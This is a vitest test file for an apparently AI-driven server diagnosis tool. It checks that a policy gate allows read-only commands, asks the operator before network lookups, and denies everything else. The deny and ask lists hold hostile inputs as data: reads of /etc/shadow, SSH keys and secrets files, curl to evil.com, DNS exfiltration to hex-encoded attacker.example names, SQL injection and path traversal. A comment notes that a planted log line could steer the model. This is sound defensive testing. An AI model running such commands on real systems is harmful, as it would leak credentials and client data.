/**
 * The read-only runbook shipped with Argos (resources/runbooks/diagnosis), loaded from the
 * real folder and run through the real gate. Two directions: the commands a despiste
 * actually needs come back `allow`, and everything the plan puts out of bounds comes
 * back `deny`. A runbook whose own steps are denied is as broken as one that lets a
 * restart through.
 */
import { describe, it, expect } from 'vitest'
import { readdirSync, readFileSync } from 'fs'
import * as path from 'path'
import { sha256Hex } from './ops-audit-pure'
import { OPS_REVEAL_ARG, OPS_REVEAL_ARG_PREFIX, OPS_REVEAL_ENV, OPS_REVEAL_TOKEN_RE } from './ops-exec-pure'
import { assembleRunbook, type LoadedRunbook } from './ops-runbook-pure'
import { classify } from './ops-gate-pure'
import { resolveHostGroups } from './ops-policy-pure'
import { planRequired } from './ops-run-pure'
import type { OpsHostRef, OpsToolInput } from './ops-types'
import { makeT } from '../shared/i18n'

const DIR = path.resolve(__dirname, '../../resources/runbooks/diagnosis')
const SCRIPTS = path.join(DIR, 'scripts')
const HOST: OpsHostRef = { id: 'h1', name: 'cm-tvedras-app', host: '10.0.0.5' }

/** Same as ops-runbook.ts hashScripts: every regular file directly in scripts/. */
function hashScripts(): Record<string, string> {
  const out: Record<string, string> = {}
  for (const e of readdirSync(SCRIPTS, { withFileTypes: true })) {
    if (e.isFile()) out[e.name] = sha256Hex(readFileSync(path.join(SCRIPTS, e.name)))
  }
  return out
}

function load(): LoadedRunbook {
  const r = assembleRunbook(
    {
      dir: DIR,
      runbookMd: readFileSync(path.join(DIR, 'RUNBOOK.md')),
      policyJson: readFileSync(path.join(DIR, 'policy.json')),
      scriptHashes: hashScripts(),
      hosts: [HOST]
    },
    makeT('en')
  )
  if (!r.ok) throw new Error(`${r.error}\n${(r.errors ?? []).join('\n')}`)
  return r.runbook
}

const runbook = load()
const groups = resolveHostGroups(runbook.policy, HOST)

/** OpsToolInput without hostId, kept as a union (a plain Omit would collapse it). */
type ToolCall = OpsToolInput extends infer T ? (T extends OpsToolInput ? Omit<T, 'hostId'> : never) : never

function decide(input: ToolCall): string {
  return classify({ ...input, hostId: HOST.id } as OpsToolInput, runbook.policy, HOST, groups).decision
}
const run = (cmd: string): string => decide({ tool: 'run', cmd })
const script = (name: string, ...args: string[]): string => decide({ tool: 'script', name, args })

/**
 * The reads that reach the network with a target the model chooses (a DNS lookup or a
 * TLS connection to any host name). Auto-approved, a model steered by a planted log line
 * could send data out of the client server through them, so they ask the operator.
 */
const NETWORK_RULES = ['^getent (hosts|ahosts|ahostsv4|ahostsv6) [A-Za-z0-9.-]+$']
const NETWORK_SCRIPTS = ['tls-check.sh']

/** The scripts that mask client data by default and show it only with reveal (and the operator's yes). */
const REVEAL_SCRIPTS = ['env-get.sh', 'pg-health.sh', 'pg-query.sh']

describe('despiste runbook: loading', () => {
  it('loads with no warnings, strict, every rule and script a read', () => {
    expect(runbook.warnings).toEqual([])
    expect(runbook.policy.strict).toBe(true)
    expect(runbook.policy.allow.length).toBeGreaterThan(30)
    expect(runbook.policy.allow.every((r) => r.class === 'read' && !!r.title)).toBe(true)
    expect(runbook.policy.scripts.every((s) => s.class === 'read' && !!s.title)).toBe(true)
    expect(runbook.policy.write).toBeUndefined()
    expect(groups).toEqual(['todos'])
  })

  it('sets no approval except ask on the reads that reach the network with a target the model chooses', () => {
    const rules = runbook.policy.allow.filter((r) => r.approval !== undefined)
    const scripts = runbook.policy.scripts.filter((s) => s.approval !== undefined)
    expect(rules.map((r) => r.cmd)).toEqual(NETWORK_RULES)
    expect(scripts.map((s) => s.name)).toEqual(NETWORK_SCRIPTS)
    expect([...rules, ...scripts].every((x) => x.approval === 'ask')).toBe(true)
  })

  it('declares reveal on exactly the scripts that mask client data, and each reveals only on the token of its own exec', () => {
    expect(runbook.policy.scripts.filter((s) => s.reveal === true).map((s) => s.name).sort()).toEqual(REVEAL_SCRIPTS)
    // The one check every masking script makes, with the names scriptExecArgv sends: the
    // reserved first argument and the variable must hold the same token of the right shape.
    const check = [
      `if [[ \${1:-} == ${OPS_REVEAL_ARG}* ]]; then`,
      `  [[ \${1#${OPS_REVEAL_ARG}} =~ ^[0-9a-f]{32}$ && \${${OPS_REVEAL_ENV}:-} == "\${1#${OPS_REVEAL_ARG}}" ]] && REVEAL=1`,
      '  shift',
      'fi',
      `unset ${OPS_REVEAL_ENV}`
    ]
    expect(OPS_REVEAL_TOKEN_RE.source).toBe('^[0-9a-f]{32}$')
    for (const name of readdirSync(SCRIPTS)) {
      const lines = readFileSync(path.join(SCRIPTS, name), 'utf8').split('\n')
      const code = lines.filter((l) => !l.trimStart().startsWith('#'))
      const reads = code.filter((l) => l.includes(OPS_REVEAL_ENV) || l.includes(OPS_REVEAL_ARG_PREFIX) || /\bREVEAL=1/.test(l))
      if (!REVEAL_SCRIPTS.includes(name)) {
        expect(reads, name).toEqual([])
        continue
      }
      expect(reads, name).toEqual([check[0], check[1], check[4]])
      const at = code.indexOf(check[0])
      expect(code.slice(at - 1, at + check.length), name).toEqual(['REVEAL=0', ...check])
    }
  })

  it('still needs no plan: an ask on a read does not make the runbook one that changes things', () => {
    expect(planRequired(runbook.policy)).toBe(false)
  })

  it('pins every script in scripts/ and nothing else', () => {
    const hashes = hashScripts()
    const pinned = Object.fromEntries(runbook.policy.scripts.map((s) => [s.name, s.sha256]))
    expect(pinned).toEqual(hashes)
    expect(Object.keys(hashes).sort()).toEqual([
      'app-status.sh', 'env-get.sh', 'log-rate.sh', 'log-window.sh', 'pg-health.sh',
      'pg-query.sh', 'proc-inspect.sh', 'snapshot.sh', 'tls-check.sh'
    ])
  })

  it('keeps every file LF-only, so the pinned hashes hold on every checkout', () => {
    for (const name of readdirSync(SCRIPTS)) {
      expect(readFileSync(path.join(SCRIPTS, name)).includes(0x0d), name).toBe(false)
    }
    expect(readFileSync(path.join(DIR, 'policy.json')).includes(0x0d)).toBe(false)
    expect(readFileSync(path.join(DIR, 'RUNBOOK.md')).includes(0x0d)).toBe(false)
  })

  it('opens RUNBOOK.md with one plain paragraph and no em or en dashes', () => {
    expect(runbook.guidelines.startsWith('# ')).toBe(true)
    expect(runbook.guidelines).not.toMatch(/[–—]/)
    expect(runbook.guidelines).toContain('Para correres na tua sessão SSH')
  })
})

describe('despiste runbook: allowed', () => {
  const allowed = [
    // Sistema e recursos
    'uptime',
    'nproc',
    'uname -r',
    'lscpu',
    'df -hT',
    'df -i',
    'free -h',
    'free -m',
    'vmstat 1 5',
    'iostat -x 1 3',
    'sar -r',
    'sar -u -f /var/log/sa/sa19 -s 15:00:00 -e 15:30:00',
    'sar -q -s 15:00:00 -e 15:30:00 -f /var/log/sa/sa28',
    'last -x -n 30 reboot shutdown',
    'w',
    'who',
    // Processos
    'ps -eo pid,ppid,pgid,sid,user,%cpu,%mem,etime,stat,cmd --sort=-%cpu',
    'ps -eo pid,ppid,pgid,sid,user,%cpu,%mem,etime,stat,cmd --sort=-%mem',
    'ps -o pid,ppid,pgid,sid,user,%cpu,%mem,etime,stat,cmd -p 4242',
    'ps -p 4242 -o pid,ppid,etime,cmd',
    'pgrep -af puma',
    'pstree -ap 4242',
    'lsof -nP -p 4242',
    'readlink /proc/123/fd/0',
    'ls -la /proc/123/fd',
    // Serviços, journal e monit
    'systemctl --failed --no-pager',
    'systemctl list-units --type=service --no-pager',
    'systemctl status pumactl_smile-saas --no-pager',
    'systemctl is-active nginx',
    'systemctl cat monit --no-pager',
    'systemctl show pumactl_smile-saas -p MainPID,ActiveState,SubState',
    'systemctl show nginx -p MainPID',
    'systemctl show nginx --no-pager -p ActiveState -p SubState,Result',
    'systemctl show nginx --property=Restart,RestartUSec,User',
    'journalctl -b -p 3 --no-pager -n 200',
    'journalctl -b -1 -p 0..4 --no-pager -n 500',
    'journalctl -b -t monit -o json --no-pager',
    "journalctl -u pumactl_smile-saas --since '2026-10-19 17:00' --until '2026-10-19 17:30' -o short-iso --no-pager -n 2000",
    'journalctl --list-boots --no-pager',
    'sudo -n journalctl -b -p 3 --no-pager -n 200',
    'sudo -n monit summary',
    'sudo -n monit status puma',
    'crontab -l',
    // Rede e HTTP
    'ss -tlnp',
    'ss -s',
    'ip -br addr',
    'ip route',
    "curl -sk -o /dev/null -w '%{http_code}' https://127.0.0.1/",
    "curl -sk -o /dev/null -w '%{http_code} %{time_total}\\n' http://localhost:3000/health",
    "curl -sk -o /dev/null -w '%{http_code}' --resolve recrutamento.cm-tvedras.pt:443:127.0.0.1 https://recrutamento.cm-tvedras.pt/",
    'sudo -n nginx -T',
    // Logs e ficheiros
    'tail -n 40 /home/wiremaze/www/smile-saas/log/puma.log',
    'tail -n 2000 /var/log/nginx/error.log',
    'head -n 100 /var/log/nginx/access.log',
    'grep -n -m 200 Timeout /home/wiremaze/www/smile-saas/log/production.log',
    "grep -c -E ' (502|504) ' /var/log/nginx/access.log",
    "zgrep -i -m 100 'oom' /var/log/nginx/error.log-20261019.gz",
    'wc -l /var/log/nginx/access.log',
    'stat /home/wiremaze/www/smile-saas/tmp/pids/puma.pid',
    'ls -la /home/wiremaze/www/smile-saas/tmp/pids',
    'ls -la /home/wiremaze/www/smile-saas/tmp/sockets',
    "find /var/log -maxdepth 2 -name '*.gz' -mmin -120",
    'find /home/wiremaze/www/smile-saas/log -maxdepth 1 -type f -newermt 2026-10-19',
    'du -xh -d 1 /home',
    'du -xh -d 1 /var/log',
    'diff -u /etc/nginx/conf.d/smile.conf /etc/nginx/conf.d/smile.conf.bak',
    'sudo -n tail -n 200 /var/log/messages',
    'sudo -n grep -m 100 -i puma /var/log/messages-20261019',
    // Aplicação
    '/usr/local/sbin/jarvis version',
    'redis-cli ping',
    'redis-cli info memory',
    'redis-cli llen queue:default',
    // Lacunas dos runbooks do wm-devsecops (docs/BASE_INTERVENTION_PLAN.md §2.1)
    'sudo -n tail -n 200 /var/log/nginx/error.log',
    'sudo -n zgrep -h -F -m 500 /admin/manager/citizen_issues/12/ /var/log/nginx/access.log.1.gz',
    'sudo -n ls -l /var/log/nginx',
    'tail -n 200 /var/www/smile/shared/log/production.log',
    'grep -n -m 50 OpenSSL /var/www/smile/shared/log/production.log',
    'ls /var/www',
    'ls -laZ /home/wiremaze/www/smile-saas/tmp/pids',
    'ruby -v',
    'node -v',
    'openssl version',
    "ruby -ropenssl -e 'puts OpenSSL::OPENSSL_LIBRARY_VERSION'",
    'gem list openssl',
    'pm2 list',
    'openssl x509 -in /etc/nginx/ssl/site.crt -noout -enddate -subject -issuer',
    'sudo -n openssl x509 -in /var/lib/pgsql/15/data/server.crt -noout -enddate -subject',
    'last -F -s 2026-11-01 -t 2026-11-02',
    'getenforce',
    'sestatus',
    'sudo -n semanage fcontext -l -C',
    'rpm -q podman buildah runc containerd.io docker-ce docker-ce-cli docker-compose-plugin container-selinux policycoreutils-python-utils',
    'xfs_info /data',
    'lsblk -f',
    'findmnt /data',
    'id wiremaze',
    'ls -laZd /data',
    'ls -d /var/lib/docker',
    'sudo -n firewall-cmd --get-active-zones',
    'sudo -n firewall-cmd --zone=public --list-all',
    'sudo -n docker ps -a',
    'sudo -n docker logs --tail 200 workspot-web',
    'docker compose ls',
    'docker version',
    'docker system df -v',
    'docker images --digests',
    'docker network ls',
    'docker volume ls',
    'docker ps -a --no-trunc --filter status=exited',
    'docker ps -a -s -f name=workspot',
    'docker ps -a --format \'table {{.Names}}\\t{{.Status}}\\t{{.Ports}}\'',
    'sudo -n docker ps --format \'{{.Names}} {{.Image}}\'',
    'docker logs -n 500 -t --since 30m workspot-web',
    'docker logs --since 2026-11-10T08:00 --until 2026-11-10T09:00 --tail 2000 workspot-web',
    'docker inspect -f \'{{json .State}}\' workspot-web',
    'sudo -n docker inspect --format \'{{.State.Status}} {{.State.OOMKilled}} {{.RestartCount}}\' workspot-web workspot-db',
    'docker inspect -f \'{{json .State.Health.Status}}\' workspot-web',
    'docker inspect -f \'{{json .Mounts}} {{json .NetworkSettings.Ports}}\' workspot-web',
    'docker inspect -f \'{{json .HostConfig.RestartPolicy}} {{.HostConfig.Memory}} {{.HostConfig.LogConfig.Type}}\' workspot-web',
    'docker image inspect -f \'{{json .RepoDigests}} {{.Created}}\' registry.cityfy.pt/workspot/web:1.4.2',
    'docker stats --no-stream',
    'docker stats --no-stream --no-trunc workspot-web workspot-db',
    'docker top workspot-web',
    'sudo -n docker port workspot-web',
    'docker diff workspot-web',
    'docker network inspect workspot_default',
    'docker compose -p workspot ps -a',
    'docker compose -p workspot top',
    'sudo -n docker compose -p workspot images',
    'docker compose -p workspot logs --tail 200 --since 1h --no-color web worker',
    '/usr/local/sbin/jarvis version --value',
    '/usr/local/sbin/jarvis run script diagnostics/installation_state',
    '/usr/local/sbin/jarvis run script diagnostics/services',
    '/usr/local/sbin/jarvis run script backup/list',
    '/usr/local/sbin/jarvis run script diagnostics/published_versions --lane=current',
    '/usr/local/sbin/jarvis run script diagnostics/update_steps --user=joao.leite',
    '/usr/local/sbin/jarvis run script diagnostics/update_summary --user=joao.leite --version=10.14.0 --lane=current --from_version=10.13.1 --from_lane=current',
    '/usr/local/sbin/jarvis run script diagnostics/update_checkup --version=10.14.0 --lane=next',
    '/usr/local/sbin/jarvis run script ruby/check --lane=next'
  ]
  it.each(allowed)('allows %s', (cmd) => {
    expect(run(cmd)).toBe('allow')
  })

  it.each([
    '/proc/123/wchan',
    '/proc/123/status',
    '/proc/123/limits',
    '/proc/loadavg',
    '/etc/os-release',
    '/etc/monitrc',
    '/etc/monit.d/puma',
    '/etc/nginx/conf.d/smile.conf',
    '/home/wiremaze/www/smile-saas/.wire-studio-version',
    '/home/wiremaze/www/smile-saas/config/puma.rb',
    '/home/wiremaze/www/smile-saas/log/puma.log',
    '/var/lib/pgsql/15/data/log/postgresql-Mon.log',
    '/var/www/smile/shared/log/production.log',
    '/var/www/smile/current/config/puma.rb',
    '/etc/docker/daemon.json'
  ])('allows reading %s', (p) => {
    expect(decide({ tool: 'read', path: p })).toBe('allow')
  })

  it.each(['/proc/123/fd', '/home/wiremaze/www/smile-saas/tmp/sockets', '/var/log/nginx'])('allows listing %s', (p) => {
    expect(decide({ tool: 'list', path: p })).toBe('allow')
  })

  it.each<[string, string[]]>([
    ['snapshot.sh', []],
    ['proc-inspect.sh', ['4242']],
    ['proc-inspect.sh', ['puma']],
    ['app-status.sh', []],
    ['app-status.sh', ['/home/wiremaze/www/smile-saas']],
    ['log-window.sh', ['/home/wiremaze/www/smile-saas/log/puma.log', '2026-10-19 17:00', '2026-10-19 17:30']],
    ['log-window.sh', ['/var/log/messages', '2026-10-19 17:00', '2026-10-19 17:30', 'monit|puma']],
    ['log-rate.sh', ['/var/log/nginx/access.log', '2026-10-19 17:00', '2026-10-19 18:00']],
    ['pg-health.sh', []],
    ['pg-health.sh', ['smile_production']],
    ['pg-query.sh', ['smile_production', 'SELECT relname, n_live_tup FROM pg_stat_user_tables ORDER BY 2 DESC LIMIT 20']],
    ['pg-query.sh', ['smile_production', 'EXPLAIN SELECT * FROM candidaturas WHERE estado = 1']],
    ['pg-query.sh', ['smile_production', 'show work_mem']],
    ['pg-query.sh', ['smile_production', 'select count(*) from pg_stat_activity']],
    ['pg-query.sh', ['smile_production', "select pid, state, query_start from pg_stat_activity where state <> 'idle'"]],
    ['pg-query.sh', ['smile_production', 'show max_connections']],
    ['pg-query.sh', ['smile_production', 'explain select 1']],
    ['pg-query.sh', ['smile_production', 'select pg_size_pretty(pg_database_size(current_database()))']],
    ['pg-query.sh', ['smile_production', 'select * from pg_locks']],
    ['pg-query.sh', ['smile_production', 'with x as (select 1) select * from x']],
    ['env-get.sh', ['wiremaze', 'WMCP_APP_NAME']]
  ])('allows script %s %j', (name, args) => {
    expect(script(name, ...args)).toBe('allow')
  })

  // The gate's sudo parser refuses `-l` and a sudo with no command, so `sudo -n -l` cannot
  // be a rule; snapshot.sh prints it under "Permissões sudo" instead.
  it.todo('allows sudo -n -l once the gate accepts it')
})

describe('despiste runbook: asks the operator', () => {
  // A host name the model picks is a way out of the client server: the lookup alone
  // carries whatever the name encodes to the name's DNS server. The operator sees it first.
  it.each([
    'getent hosts recrutamento.cm-tvedras.pt',
    'getent ahostsv4 4a6f616f.attacker.example'
  ])('asks before %s', (cmd) => {
    expect(run(cmd)).toBe('ask')
  })

  it.each<string[]>([
    ['recrutamento.cm-tvedras.pt'],
    ['127.0.0.1:443', 'recrutamento.cm-tvedras.pt'],
    ['recrutamento.cm-tvedras.pt:8443'],
    ['73656372657420726f77.attacker.example:443']
  ])('asks before tls-check.sh %j, never runs it on its own', (...args) => {
    const d = script('tls-check.sh', ...args)
    expect(d).toBe('ask')
    expect(d).not.toBe('allow')
  })
})

describe('despiste runbook: reveal', () => {
  const reveal = (name: string, ...args: string[]): string => decide({ tool: 'script', name, args, reveal: true })

  it.each<[string, string[]]>([
    ['pg-query.sh', ['smile_production', 'SELECT id, email FROM users LIMIT 5']],
    ['pg-query.sh', ['smile_production', 'select count(*) from pg_stat_activity']],
    ['env-get.sh', ['wiremaze', 'WMCP_DATABASE_URL']],
    ['pg-health.sh', ['smile_production']],
    ['pg-health.sh', []]
  ])('runs %s %j on its own masked, and asks the operator to reveal it', (name, args) => {
    expect(script(name, ...args)).toBe('allow')
    expect(reveal(name, ...args)).toBe('ask')
  })

  it.each<[string, string[]]>([
    ['snapshot.sh', []],
    ['proc-inspect.sh', ['puma']],
    ['app-status.sh', []],
    ['log-window.sh', ['/var/log/messages', '2026-10-19 17:00', '2026-10-19 17:30']],
    ['log-rate.sh', ['/var/log/nginx/access.log', '2026-10-19 17:00', '2026-10-19 18:00']],
    ['tls-check.sh', ['recrutamento.cm-tvedras.pt']]
  ])('refuses reveal on %s, which masks nothing', (name, args) => {
    expect(reveal(name, ...args)).toBe('deny')
  })

  it('refuses a reveal whose call would be refused anyway', () => {
    expect(reveal('pg-query.sh', 'smile', 'DELETE FROM users')).toBe('deny')
    expect(reveal('env-get.sh', 'wiremaze', 'PATH')).toBe('deny')
  })
})

describe('despiste runbook: refused', () => {
  const refused = [
    // Fica de fora (#fora)
    'bundle exec rails runner \'puts 1\'',
    'bundle exec rails console',
    'bundle exec rake db:migrate',
    '/usr/local/sbin/jarvis run update',
    '/usr/local/sbin/jarvis',
    // Jarvis: só os comandos do catálogo que não alteram nada
    '/usr/local/sbin/jarvis run script app/restart',
    '/usr/local/sbin/jarvis run script app/test_rails',
    '/usr/local/sbin/jarvis run script backup/create',
    'sudo /usr/local/sbin/jarvis run script system/fix_permissions --mode=all',
    '/usr/local/sbin/jarvis run script update_app/production --user=joao',
    '/usr/local/sbin/jarvis run script diagnostics/update_steps --user=joao --timing=true',
    '/usr/local/sbin/jarvis run script diagnostics/../app/restart',
    // Docker, firewall, SELinux e pacotes: só leitura
    'sudo -n docker inspect workspot-web',
    'sudo -n docker exec workspot-web env',
    'sudo -n docker restart workspot-web',
    'sudo -n docker logs workspot-web',
    'sudo -n docker run --rm hello-world',
    'docker inspect workspot-web',
    'docker inspect -f \'{{json .}}\' workspot-web',
    'docker inspect -f \'{{json .Config}}\' workspot-web',
    'docker inspect -f \'{{json .Config.Env}}\' workspot-web',
    'sudo -n docker inspect -f \'{{range .Config.Env}}{{.}}{{end}}\' workspot-web',
    'docker inspect -f \'{{json .Config.Labels}}\' workspot-web',
    'docker inspect -f \'{{json .Config.Cmd}}\' workspot-web',
    'docker inspect -f \'{{json .HostConfig}}\' workspot-web',
    'docker inspect -f \'{{json .HostConfig.LogConfig}}\' workspot-web',
    'docker ps --format \'{{.Labels}}\'',
    'docker ps --format json',
    'docker ps -a --filter label=secret=x',
    'docker logs -f --tail 10 workspot-web',
    'docker logs --since 30m workspot-web',
    'docker stats',
    'docker stats workspot-web',
    'docker events',
    'docker history workspot-web',
    'docker volume inspect workspot_data',
    'docker cp workspot-web:/app/config/settings.yml /home/wiremaze/x',
    'docker system prune -f',
    'docker network rm workspot_default',
    'docker compose -p workspot config',
    'docker compose -p workspot logs',
    'docker compose -p workspot logs -f --tail 10',
    'docker compose -p workspot restart web',
    'docker compose -p workspot exec web env',
    'docker compose -p workspot down',
    'docker compose -f /home/wiremaze/www/app/docker-compose.yml ps',
    'sudo -n firewall-cmd --zone=public --remove-service=dhcpv6-client',
    'sudo -n firewall-cmd --reload',
    'sudo -n semanage fcontext -a -e /var/lib/docker /data/docker',
    'sudo restorecon -R -v /data',
    'rpm -e podman',
    'rpm -qa',
    'pm2 restart all',
    'pm2 jlist',
    'gem install openssl',
    "ruby -e 'puts 1'",
    'openssl x509 -in /etc/nginx/ssl/site.key -noout -enddate',
    'openssl x509 -in /etc/nginx/ssl/site.pem -noout -enddate',
    'openssl x509 -in /etc/nginx/ssl/site.crt -text',
    'ls -la /data',
    'ls -ld /root/.ssh',
    'sudo -n tail -n 200 /var/log/secure',
    'tail -n 50 /var/www/smile/shared/config/database.yml',
    'curl -sI https://download.docker.com/linux/rhel/docker-ce.repo',
    'systemctl restart nginx',
    // systemctl show: every property from the closed list, never the environment
    'systemctl show nginx',
    'systemctl show nginx -p Environment',
    'systemctl show nginx -p MainPID,Environment',
    'systemctl show nginx -p EnvironmentFiles',
    'systemctl show nginx --property=MainPID,EnvironmentFiles',
    'systemctl show nginx -p MainPID -p Environment',
    'systemctl show nginx -p MainPIDEnvironment',
    'systemctl show nginx,MainPID',
    'systemctl stop pumactl_smile-saas',
    'systemctl start pumactl_smile-saas',
    'systemctl reload nginx',
    'sudo -n systemctl restart nginx',
    'sudo -n monit start puma',
    'sudo -n monit stop puma',
    'sudo -n monit monitor puma',
    'sudo -n monit unmonitor puma',
    'sudo -n monit reload',
    'sudo -n nginx -s reload',
    'nginx -s reload',
    'kill 123',
    'kill -9 123',
    'pkill puma',
    'curl -X POST https://127.0.0.1/',
    'curl -sk -d a=1 https://127.0.0.1/',
    'curl -sk --data-binary x https://127.0.0.1/',
    'curl -sk -F f=x https://127.0.0.1/',
    'curl -sk -T x https://127.0.0.1/',
    'curl -sk -o /home/wiremaze/x https://127.0.0.1/',
    'curl -sk -K /home/wiremaze/c https://127.0.0.1/',
    "curl -sk -w '@/etc/passwd x' https://127.0.0.1/",
    "curl -sk -w '%output{x}' https://127.0.0.1/",
    'curl https://example.com/',
    'curl -sk https://127.0.0.1.evil.com/',
    'curl -sk http://127.0.0.1@evil.com/',
    'curl -sk -L https://127.0.0.1/',
    'curl -sk --resolve evil.com:443:127.0.0.1 https://example.com/',
    'curl -sk --resolve example.com:443:10.0.0.9 https://example.com/',
    'curl -sk --resolve example.com:80:127.0.0.1 http://example.com/',
    'strace -p 123',
    'gdb -p 123',
    'tcpdump -i any',
    'find /var/log -name x',
    'find /var/log -maxdepth 2 -exec cat {} +',
    "find /var/log -maxdepth 2 -exec cat '{}' ';'",
    'find /var/log -maxdepth 2 -delete',
    'find /var/log -maxdepth 2 -fprint /home/wiremaze/x',
    'find /var/log -maxdepth 2 -fls /home/wiremaze/x',
    'find /var/log -maxdepth 2 -execdir ls',
    'find /var/log -maxdepth 2 -ok ls',
    'find / -maxdepth 2 -name x',
    'du -xh -d 1 /',
    'du -sh /',
    'grep -r x /var/log',
    'grep -R -m 5 x /var/log',
    'grep -m 5 -f /home/wiremaze/p /var/log/messages',
    'grep -m 5 --include=x x /var/log/nginx/error.log',
    'grep -m 5 -d recurse x /var/log',
    'grep -m 5 x /etc/passwd',
    'top',
    'top -b -n 1',
    'htop',
    'less /var/log/messages',
    'vi /etc/nginx/nginx.conf',
    'watch uptime',
    'cat /etc/shadow',
    'sudo -n cat /etc/shadow',
    'tail -n 5 /home/w/wmcp.env',
    'tail -n 5 /home/w/www/app/.env',
    'tail -n 5 /home/w/www/app/config/database.yml',
    'grep -m 5 password /home/w/www/app/config/database.yml',
    'tail -n 5 /home/w/www/app/config/master.key',
    'tail -n 5 /home/w/www/app/config/secrets.yml',
    'tail -n 5 /home/app/www/app/config/application.yml',
    'head -n 5 /var/www/smile/shared/config/application.yml',
    'grep -m 5 password /home/app/www/app/config/application.production.yml',
    'tail -n 5 /home/app/www/app/config/secrets/production.yml',
    'tail -n 5 /proc/1/environ',
    'journalctl -f',
    'journalctl --no-pager',
    'journalctl --vacuum-size=1M',
    'journalctl -b --file /home/w/x',
    'journalctl -b --rotate',
    'tail -f /var/log/messages',
    'tail -n 100 /var/log/../../etc/shadow',
    'ss -K dst 10.0.0.1',
    'sar -o /home/w/sa 1 3',
    'ps eww',
    'ps -eo pid,cmd e',
    'redis-cli flushall',
    'redis-cli -a secret ping',
    'redis-cli config set maxmemory 1',
    'crontab -r',
    'crontab -e',
    'tail -n 100 /var/log/nginx/error.log | grep x',
    'uptime; reboot',
    'sudo -n tail -n 5 /etc/sudoers',
    'sudo -n -l',
    'sudo -i'
  ]
  it.each(refused)('refuses %s', (cmd) => {
    expect(run(cmd)).toBe('deny')
  })

  it.each([
    '/home/w/www/app/config/database.yml',
    '/home/w/www/app/config/credentials.yml.enc',
    '/home/w/www/app/config/master.key',
    '/home/w/www/app/.env',
    '/home/w/wmcp.env',
    '/proc/1/environ',
    '/proc/1/mem',
    '/proc/1/cwd',
    '/etc/shadow',
    '/etc/sudoers',
    '/etc/nginx/ssl/site.key',
    '/home/w/.ssh/id_rsa',
    '/home/w/.bash_wmcp',
    '/root/.bash_history',
    '/etc/passwd',
    '/var/www/smile/shared/config/database.yml',
    '/var/www/smile/shared/config/master.key',
    '/home/w/www/app/.docker/config.json',
    '/etc/docker/certs.d/registry/client.key',
    '/home/app/www/app/config/application.yml',
    '/var/www/smile/shared/config/application.yml',
    '/home/app/www/app/config/secrets/production.yml'
  ])('refuses reading %s', (p) => {
    expect(decide({ tool: 'read', path: p })).toBe('deny')
  })

  it('refuses listing a secrets folder', () => {
    expect(decide({ tool: 'list', path: '/home/app/www/app/config/secrets' })).toBe('deny')
  })

  it('refuses any write', () => {
    expect(decide({ tool: 'write', path: '/var/log/x', content: 'x' })).toBe('deny')
  })

  it.each<[string, string[]]>([
    ['snapshot.sh', ['x']],
    ['proc-inspect.sh', ['-9']],
    ['proc-inspect.sh', ['1', '2']],
    ['app-status.sh', ['/home/w/www/../../etc']],
    ['app-status.sh', ['/etc/nginx']],
    ['log-window.sh', ['/etc/shadow', '2026-10-19 17:00', '2026-10-19 17:30']],
    ['log-window.sh', ['/home/w/www/app/config/database.yml', '2026-10-19 17:00', '2026-10-19 17:30']],
    ['log-window.sh', ['/home/w/wmcp.env', '2026-10-19 17:00', '2026-10-19 17:30']],
    ['log-window.sh', ['/var/log/../../etc/shadow', '2026-10-19 17:00', '2026-10-19 17:30']],
    ['log-rate.sh', ['/var/log/nginx/access.log', 'x', 'y', 'z']],
    ['pg-health.sh', ['db; drop table x']],
    ['pg-query.sh', ['smile', 'DELETE FROM users']],
    ['pg-query.sh', ['smile', 'UPDATE users SET admin = true']],
    ['pg-query.sh', ['smile', 'EXPLAIN ANALYZE SELECT * FROM t']],
    ['pg-query.sh', ['smile', 'explain (analyze, buffers) select 1']],
    ['pg-query.sh', ['smile', 'SELECT 1; DROP TABLE users']],
    ['pg-query.sh', ['smile', 'select pg_terminate_backend(123)']],
    ['pg-query.sh', ['smile', 'select 1 \\g /tmp/x']],
    // A Unicode-escaped identifier hides the name; a function that runs SQL given as
    // text hides it behind ||. pg-query.sh's check_sql refuses both as well.
    ['pg-query.sh', ['smile', `SELECT U&"pg!0074erminate_backend" UESCAPE '!' (pid) FROM pg_stat_activity`]],
    ['pg-query.sh', ['smile', "SELECT * FROM ts_stat('SELECT pg_'||'terminate_backend(1)::text::tsvector')"]],
    ['pg-query.sh', ['smile', "select ts_rewrite('a'::tsquery, 'select 1')"]],
    ['pg-query.sh', ['smile', "select query_to_xml('select 1', true, false, '')"]],
    ['pg-query.sh', ['smile', "select * from CROSSTAB('select 1')"]],
    ['env-get.sh', ['wiremaze', 'PATH']],
    ['env-get.sh', ['/home/wiremaze/wmcp.env', 'WMCP_X']],
    ['tls-check.sh', ['-connect', 'x']],
    ['rm.sh', []]
  ])('refuses script %s %j', (name, args) => {
    expect(script(name, ...args)).toBe('deny')
  })
})
